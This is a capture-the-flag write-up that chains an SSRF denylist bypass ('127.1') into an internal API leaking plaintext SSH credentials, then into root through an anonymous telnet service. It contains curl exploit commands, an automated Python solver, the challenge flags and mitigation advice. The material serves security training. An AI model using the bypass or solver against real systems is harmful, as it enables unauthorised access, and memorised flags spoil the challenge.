# TechCorp Internal Portal (!)

| Field              | Details                              |
|--------------------|--------------------------------------|
| **Group**          | `CYBERSENSEI-EH`                     |
| **Team Name**      | `Challenge Author`                   |
| **Category**       | `Web` (chains into PrivEsc)          |
| **Difficulty**     | `Medium`                             |
| **Points**         | `350 pts`                            |
| **Author**         | `sparta@cybersensei`                 |
| **Date**           | `4th December 2026`                  |
| **Flag**           | `sensei{REDACTED}`                   |

---

## Synopsis (!)

TechCorp's internal tools portal exposes a "URL Health Checker" that lets an
attacker pivot (SSRF) into a loopback-only internal API, leaking an employee
directory that includes SSH credentials. Four of the five credential sets are
decoys; only one belongs to a real account. SSH access as that account
reveals a second internal-only service a legacy telnet daemon that hands
out a **root** shell to anyone who logs in anonymously. Two flags: one for
the SSH foothold, one for root.

---

## Skills Required (!)

- Basic HTTP request crafting (`curl`, Burp, or browser dev tools)
- Understanding of SSRF and why "block private IPs" filters are easy to get
  wrong
- Comfort reading small Flask/Python source files
- Basic SSH usage
- Basic Linux enumeration (`ss`/`netstat`) and `telnet`

## Skills Learned (!)

- Why **string-based** SSRF denylists fail: alternate IPv4 notations
  (`127.1`, octal, hex, decimal) resolve to the same address the OS
  resolver would reach via `127.0.0.1`, but don't match a literal-string
  blocklist
- How internal/"trusted network" APIs become exploitable the moment
  *anything* on the host can reach them on your behalf
- Why planting multiple decoy credentials alongside one real one defeats
  "find a leak, assume it's valid" thinking you have to verify
- How a legacy service that (a) skips authentication and (b) never drops
  privileges turns into instant root, and why that's a realistic, commonly
  seen misconfiguration class (not a single specific CVE)

---


**Tools Used:**

| Tool | Purpose |
|------|---------|
| `curl` | Manually driving the SSRF proxy and inspecting JSON responses |
| `nmap` | Initial port discovery against the exposed box |
| `ffuf` | Attempted internal path discovery through the SSRF proxy (see dead end below) |
| `ssh` | Logging in with the leaked real credential |
| `ss` / `netstat` | Internal service recon once a shell is obtained |
| `telnet` | Exploiting the legacy anonymous-login service |

---

## Enumeration (!)

### Analyzing Source / Challenge Files (*)

The homepage (`http://169.58.104.39:8080/`) advertises one feature:

```
URL Health Checker /tools/healthcheck?url=https://example.com
Checks whether a given URL is reachable and returns its status code.
```

Viewing the page source (not the rendered page `curl` or "View Page
Source") turns up a leftover developer comment:

```html
<!--
  TODO(dthompson): finish wiring the employee directory service into
  this portal before the HR migration deadline. for now it's still
  just running standalone on :5000 internally, same box. remove this
  comment once the proper /directory route is live. - D.T.
-->
```

**Key observations so far:**

1. There's a URL-fetching feature a classic SSRF candidate.
2. There's an "employee directory service" running internally on port
   `5000`, on the *same box* a concrete target for the SSRF to reach.
3. The comment is signed "D.T." worth remembering once credentials start
   showing up later in the chain.

---

## Vulnerability Analysis (!)

### Finding the Bug (!)

The health-check endpoint fetches a user-supplied URL server-side. Its
filter is meant to block internal network ranges, but the loopback check is
done against **literal hostname strings**, not the resolved address:

```python
# app/public_app.py annotated
BLOCKED_LOOPBACK_HOSTNAMES = ("127.0.0.1", "localhost")

def is_blocked(hostname, ip):
    if hostname.lower() in BLOCKED_LOOPBACK_HOSTNAMES:
        # ↑ Only catches these two EXACT spellings of loopback.
        return True
    if ip is None:
        return True
    return ip.startswith(PRIVATE_PREFIXES)
    # ↑ PRIVATE_PREFIXES deliberately does NOT include "127." otherwise
    #   every alternate loopback notation would be blocked too, since they
    #   all resolve to a 127.x address regardless of denylist bypass.
```

`127.1` is accepted by the OS resolver (`inet_aton`-style parsing) as
shorthand for `127.0.0.1` the first number fills the first octet, the
second fills the rest:

```
$ python3 -c "import socket; print(socket.gethostbyname('127.1'))"
127.0.0.1
```

Since `"127.1"` is never compared against `BLOCKED_LOOPBACK_HOSTNAMES`, it
sails straight through the filter while resolving to the exact address the
filter was trying to stop.

**Root cause:** `CWE-918 Server-Side Request Forgery`, compounded by a
denylist that checks the *literal string* the client sent instead of
normalizing to the *resolved* address before deciding.

---

## Exploitation (!)

### Step 1 Confirm the loopback bypass (!)

```bash
# The "obvious" spellings are blocked:

curl -s "http://169.58.104.39:8080/tools/healthcheck?url=http://127.0.0.1"

# {"error":"Access to internal network ranges is restricted.","resolved_ip":"127.0.0.1"}


# 127.1 is not:

curl -s "http://169.58.104.39:8080/tools/healthcheck?url=http://127.1"

# {"error":"request failed: HTTPConnectionPool(host='127.1', port=80): Max retries exceeded with url: / (Caused by NewConnectionError(\"HTTPConnection(host='127.1', port=80): Failed to establish a new connection: [Errno 111] Connection refused\"))"}

```

The "connection refused" (rather than the 403 "restricted" error) is the
tell: the request actually reached the loopback interface this time there
just wasn't anything listening on port 80. That's what points toward trying
the port mentioned in the TODO comment: `5000`.


### Step 2 Enumerate the internal API through the SSRF (!)

```bash
curl -s "http://169.58.104.39:8080/tools/healthcheck?url=http://127.1:5000/api/v1/user" | jq
```

```json
{
  "body_preview": "[{\"department\":\"IT Support\",\"id\":\"jsmith\",\"name\":\"John Smith\"},{\"department\":\"Human Resources\",\"id\":\"agupta\",\"name\":\"Aisha Gupta\"},{\"department\":\"Finance\",\"id\":\"mkelly\",\"name\":\"Mike Kelly\"},{\"department\":\"Marketing\",\"id\":\"rpatel\",\"name\":\"Raj Patel\"},{\"department\":\"DevOps\",\"id\":\"dthompson\",\"name\":\"Dana Thompson\"}]\n",
  "requested_url": "http://127.1:5000/api/v1/user",
  "resolved_ip": "127.0.0.1",
  "status_code": 200
}

```

This returns a directory of five employees names and departments only, no
credentials yet.

**Dead end worth noting:** before finding the right port, it's tempting to
fuzz for it with `ffuf` through the SSRF proxy. The outer `/tools/healthcheck`
endpoint **always** returns HTTP 200 regardless of what the inner request
actually got back (connection refused, 404, or a real 200 are all wrapped
inside a 200 JSON response), so `ffuf -mc 200` or a loose content filter like
`-fr "error"` produces a wall of false positives every path looks like a
"hit." The fix is filtering on content that's actually distinctive (e.g.
Flask's literal `"Not Found"` 404 body, or positive-matching on a string that
only a real result would contain), not on the outer status code.

### Step 3 Pull each employee's full record (!)

```bash
for id in jsmith agupta mkelly rpatel dthompson; do
  curl -s "http://169.58.104.39:8080/tools/healthcheck?url=http://127.1:5000/api/v1/user?id=$id" | jq
done
```

```json
{
  "body_preview": "{\"department\":\"IT Support\",\"id\":\"jsmith\",\"name\":\"John Smith\",\"ssh_password\":\"Summer2023!\",\"ssh_user\":\"jsmith\"}\n",
  "requested_url": "http://127.1:5000/api/v1/user?id=jsmith",
  "resolved_ip": "127.0.0.1",
  "status_code": 200
}
{
  "body_preview": "{\"department\":\"Human Resources\",\"id\":\"agupta\",\"name\":\"Aisha Gupta\",\"ssh_password\":\"Winter2022#\",\"ssh_user\":\"agupta\"}\n",
  "requested_url": "http://127.1:5000/api/v1/user?id=agupta",
  "resolved_ip": "127.0.0.1",
  "status_code": 200
}
{
  "body_preview": "{\"department\":\"Finance\",\"id\":\"mkelly\",\"name\":\"Mike Kelly\",\"ssh_password\":\"Finance#99\",\"ssh_user\":\"mkelly\"}\n",                                                                                                                                             
  "requested_url": "http://127.1:5000/api/v1/user?id=mkelly",
  "resolved_ip": "127.0.0.1",
  "status_code": 200
}
{
  "body_preview": "{\"department\":\"Marketing\",\"id\":\"rpatel\",\"name\":\"Raj Patel\",\"ssh_password\":\"Market!ng1\",\"ssh_user\":\"rpatel\"}\n",                                                                                                                                            
  "requested_url": "http://127.1:5000/api/v1/user?id=rpatel",
  "resolved_ip": "127.0.0.1",
  "status_code": 200
}
{
  "body_preview": "{\"department\":\"DevOps\",\"id\":\"dthompson\",\"name\":\"Dana Thompson\",\"ssh_password\":\"D3vOps!2024\",\"ssh_user\":\"dthompson\"}\n",                                                                                                                                    
  "requested_url": "http://127.1:5000/api/v1/user?id=dthompson",
  "resolved_ip": "127.0.0.1",
  "status_code": 200
}

```


Each record includes an `ssh_user` / `ssh_password` pair. Per the event's
decoy rule *"strings that don't match the format are likely decoys or
intermediate steps"* the same applies here: four of these five credential
sets look equally plausible, but only one corresponds to a real system
account. The only way to know which is to try them. Remember "Be mindful of 2222."
In the challenge description? We will ssh using port 2222.

```
jsmith   / Summer2023!    -> no such user
agupta   / Winter2022#    -> no such user
mkelly   / Finance#99     -> no such user
rpatel   / Market!ng1     -> no such user
dthompson/ D3vOps!2024    -> works
```

Note also: `dthompson` matches the initials "D.T." from the TODO comment
found in Step 1's recon a hint tying the two earlier clues together.

### Step 4 SSH in and get the user flag (!)

```bash
ssh -p 2222 dthompson@169.58.104.39
# password: D3vOps!2024
$ cat user.txt
```

**Output:**

```
sensei{ssrf_t0_internal_api_g0t_m3_a_f00th0ld}
```


### Step 5 Recon for privesc (!)

```bash
dthompson@box:~$ ss -tlnp

Netid         State          Recv-Q         Send-Q                 Local Address:Port                  Peer Address:Port         Process         
udp           UNCONN         0              0                         127.0.0.11:51498                      0.0.0.0:*                            
tcp           LISTEN         0              128                          0.0.0.0:8080                       0.0.0.0:*                            
tcp           LISTEN         0              4096                      127.0.0.11:35325                      0.0.0.0:*                            
tcp           LISTEN         0              128                          0.0.0.0:2222                       0.0.0.0:*                            
tcp           LISTEN         0              16                         127.0.0.1:21                         0.0.0.0:*                            
tcp           LISTEN         0              128                        127.0.0.1:5000                       0.0.0.0:*                            
tcp           LISTEN         0              128                             [::]:2222                          [::]:*                            
```

Port `21` is listening but only on loopback, and wasn't visible from outside
the box at all in the initial `nmap` scan it's only reachable now that
there's a shell on the host itself.

### Getting the Root Flag (!)

```bash
dthompson@box:~$ telnet 127.0.0.1 21
```

```
LegacyOS telnetd (build 1998.11) - internal diagnostics service
*** This service is for internal maintenance only ***

login:
```

Pressing Enter (or typing `anonymous`) at the login prompt no password is
ever asked for:

```
Anonymous access granted. Welcome, guest.
# whoami
root
# cat /root/root.txt
```

**Output:**

```
sensei{4n0nym0us_t3ln3t_h4nd3d_m3_r00t}
```

---

## Full Solver Script (*)

```python
#!/usr/bin/env python3
"""
Challenge : TechCorp Internal Portal (Boot2Root)
Event     : CYBERSENSEI-EH Hacknight
Team      : TEAMXX
Category  : Web / Privilege Escalation
Author    : sparta@cybersensei
"""

import re
import time
import requests
import paramiko

TARGET = "169.58.104.39"
WEB_PORT = 8080
SSH_PORT = 2222

HEALTHCHECK = f"http://{TARGET}:{WEB_PORT}/tools/healthcheck"


def ssrf_get(internal_path: str) -> dict:
    """Pivot through the public app's SSRF bug to reach the internal API."""
    inner_url = f"http://127.1:5000{internal_path}"
    r = requests.get(HEALTHCHECK, params={"url": inner_url}, timeout=10)
    r.raise_for_status()
    return r.json()


def test_ssh(user, password) -> bool:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(TARGET, port=SSH_PORT, username=user,
                        password=password, timeout=5)
        client.close()
        return True
    except paramiko.AuthenticationException:
        return False


def find_real_credentials():
    print("[*] Enumerating employee directory via SSRF...")
    directory = ssrf_get("/api/v1/user")
    print(f"[*] Found {len(directory)} employee records")

    for emp in directory:
        record = ssrf_get(f"/api/v1/user?id={emp['id']}")
        user, password = record["ssh_user"], record["ssh_password"]
        print(f"    -> trying {user}:{password}")
        if test_ssh(user, password):
            print(f"[+] {user}:{password} is a REAL account")
            return user, password
        print(f"[-] {user}:{password} rejected (decoy)")

    raise RuntimeError("No working credentials found")


def get_user_flag(user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(TARGET, port=SSH_PORT, username=user, password=password)
    _, stdout, _ = client.exec_command("cat ~/user.txt")
    return client, stdout.read().decode().strip()


def get_root_flag(client):
    """
    Use the SSH foothold to reach the legacy telnetd on 127.0.0.1:21,
    which hands out a root shell on an anonymous/blank login.
    """
    shell = client.invoke_shell()
    time.sleep(1)
    shell.recv(4096)

    shell.send("telnet 127.0.0.1 21\n")
    time.sleep(1)
    shell.recv(4096)          # banner + "login: " prompt

    shell.send("\n")           # blank/anonymous login
    time.sleep(1)
    shell.recv(4096)

    shell.send("cat /root/root.txt\n")
    time.sleep(1)
    output = shell.recv(4096).decode(errors="ignore")

    match = re.search(r"sensei\{[^}]+\}", output)
    return match.group(0) if match else output.strip()


def solve():
    user, password = find_real_credentials()
    client, user_flag = get_user_flag(user, password)
    print(f"[+] User flag: {user_flag}")

    root_flag = get_root_flag(client)
    print(f"[+] Root flag: {root_flag}")
    client.close()


if __name__ == "__main__":
    solve()
```

**Output:**

```
[*] Enumerating employee directory via SSRF...
[*] Found 5 employee records
    -> trying jsmith:Summer2023!
[-] jsmith:Summer2023! rejected (decoy)
    -> trying agupta:Winter2022#
[-] agupta:Winter2022# rejected (decoy)
    -> trying mkelly:Finance#99
[-] mkelly:Finance#99 rejected (decoy)
    -> trying rpatel:Market!ng1
[-] rpatel:Market!ng1 rejected (decoy)
    -> trying dthompson:D3vOps!2024
[+] dthompson:D3vOps!2024 is a REAL account
[+] User flag: sensei{ssrf_t0_internal_api_g0t_m3_a_f00th0ld}
[+] Root flag: sensei{4n0nym0us_t3ln3t_h4nd3d_m3_r00t}
```

Note: the `time.sleep()` calls in `get_root_flag()` are a simplified,
timing-based way to drive an interactive `telnet` session over SSH fine
for a controlled challenge box, but fragile against real latency. A more
robust version would use `pexpect` and wait for exact prompt strings instead
of fixed delays.

---

## Mitigation / Lessons Learned (*)

- **Vulnerability:** `CWE-918 Server-Side Request Forgery (SSRF)`
  **Fix:** Normalize the hostname to its resolved IP (e.g. Python's
  `ipaddress` module) and check *that* against a denylist/allowlist, instead
  of comparing literal hostname strings. Better still: use an allowlist of
  specific destinations the feature legitimately needs, not a denylist of
  everything it shouldn't reach.
- **Vulnerability:** `CWE-522 Insufficiently Protected Credentials`
  **Fix:** An internal API should never hand back plaintext passwords over
  HTTP to anything that can reach it especially not to a service that
  itself proxies arbitrary user-supplied URLs. Credentials belong in a
  secrets manager, not a directory lookup response.
- **Vulnerability:** `CWE-287 / CWE-250 Improper Authentication / Excessive Privilege`
  **Fix:** Decommission legacy services that were never properly
  decommissioned. If a service must stay, it should (a) require real
  authentication and (b) drop privileges immediately after binding its
  socket, rather than running as root for its entire lifetime.

---

## References (*)

- [OWASP SSRF Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html) canonical SSRF prevention guidance
- [CWE-918: Server-Side Request Forgery](https://cwe.mitre.org/data/definitions/918.html)
- [CWE-287: Improper Authentication](https://cwe.mitre.org/data/definitions/287.html)

---

> *"The filter didn't lie about blocking 127.0.0.1 it just never learned that 127.0.0.1 has aliases."*
>
> `sparta@cybersensei` | CYBERSENSEI-EH

---

**Note on flag redaction:** per the event's flag rules, the metadata table
above is intentionally left as `sensei{REDACTED}`. The real flags are shown
in the body above as proof of a working solve unredact the metadata table
once the organizers confirm submissions are closed.